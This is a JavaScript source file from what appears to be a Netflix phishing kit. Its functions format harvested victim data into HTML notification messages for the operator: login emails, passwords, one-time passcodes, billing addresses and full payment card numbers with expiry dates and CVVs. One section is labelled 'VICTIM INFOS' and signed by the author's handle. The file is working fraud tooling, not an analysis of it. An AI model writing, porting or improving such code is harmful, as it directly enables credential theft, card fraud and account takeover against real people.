'use strict';

/**
 * Notification bodies — byte-for-byte the same layout as the PHP `$message`
 * chains in server/api/*.php, with the interpolated values HTML-escaped
 * (PHP pasted raw input into `parse_mode: HTML`, which broke the message on
 * any `<` in the payload).
 */

const config = require('../config');
const { escapeHtml } = require('./format');
const { getBrowser, getOs, getLanguage, getUserAgent, getReferer } = require('./request');

const code = (value) => `<code>${escapeHtml(value)}</code>`;

function contextBlock(req) {
  if (!config.appendContext || !req) return '';
  const lines = [
    '',
    '',
    '=== 🧾 CONTEXT ===',
    `🖥 OS:          <code>${escapeHtml(getOs(getUserAgent(req)))}</code>`,
    `🧭 Browser:     <code>${escapeHtml(getBrowser(getUserAgent(req)))}</code>`,
    `🗣 Language:    <code>${escapeHtml(getLanguage(req))}</code>`,
    `📎 Referer:     <code>${escapeHtml(getReferer(req) || 'direct')}</code>`
  ];
  return lines.join('\n');
}

function login({ sessionId, username, ip, date, req }) {
  let body = '=== Netflix Email ===\n';
  body += `👤 User:          ${code(username)}\n`;
  body += `🌐 IP :        ${code(ip)}\n`;
  body += `📅 Date:             ${code(date)}\n`;
  body += `🆔 Session ID:        ${code(sessionId)}\n\n`;
  body += '======';
  return body + contextBlock(req);
}

function password({ sessionId, email, password: secret, ip, date, req }) {
  let body = '=== Netflix Login ===\n';
  body += `👤 Email: ${code(email)}\n`;
  body += `👤 Password: ${code(secret)}\n`;
  body += `🌐 IP Address: ${code(ip)}\n`;
  body += `📅 Date: ${code(date)}\n`;
  body += `🆔 Session ID: ${code(sessionId)}\n\n`;
  return body + contextBlock(req);
}

function otp({ sessionId, otp: value, ip, date, req }) {
  let body = '=== 🔐 OTP 🔐 ===\n';
  body += `👤 OTP:          ${code(value)}\n`;
  body += `🌐 IP Address:        ${code(ip)}\n`;
  body += `📅 Date:             ${code(date)}\n`;
  body += `🆔 Session ID:        ${code(sessionId)}\n\n`;
  body += '=== by @ykrid ===';
  return body + contextBlock(req);
}

function resend({ sessionId, ip, date, req }) {
  let body = `=== 🔐 Resend Requested - ${escapeHtml(sessionId)} 🔐 ===\n`;
  body += `🌐 IP Address:        ${code(ip)}\n`;
  body += `📅 Date:             ${code(date)}\n`;
  body += `🆔 Session ID:        ${code(sessionId)}\n\n`;
  body += '=== by @ykrid ===';
  return body + contextBlock(req);
}

function billing({ address, city, state, zip, ip, date, req }) {
  let body = '=== 📍 Billing 📍 ===\n';
  body += `🗺️ Street Address:          ${code(address)}\n`;
  body += `🗺️ City:          ${code(city)}\n`;
  body += `🗾 State:          ${code(state)}\n`;
  body += `🗾 ZIP Code:          ${code(zip)}\n`;
  body += `🌐 IP Address:        ${code(ip)}\n`;
  body += `📅 Date:             ${code(date)}\n`;
  return body + contextBlock(req);
}

function payment({ cardName, cardNumber, expiryDate, ccv, ip, date, req }) {
  let body = '=== ♦️♦️ CARD ♦️♦️ ===\n';
  body += `💳 Card Name:     ${code(cardName)}\n`;
  body += `💳 Card Number:     ${code(cardNumber)}\n`;
  body += `💳 Expiry Date:     ${code(expiryDate)}\n`;
  body += `💳 CVV:             ${code(ccv)}\n`;
  body += '=== 🕵️ VICTIM INFOS ===\n';
  body += `🌐 IP Address:      ${code(ip)}\n`;
  body += `📅 Date:           ${code(date)}\n`;
  return body + contextBlock(req);
}

module.exports = { login, password, otp, resend, billing, payment };
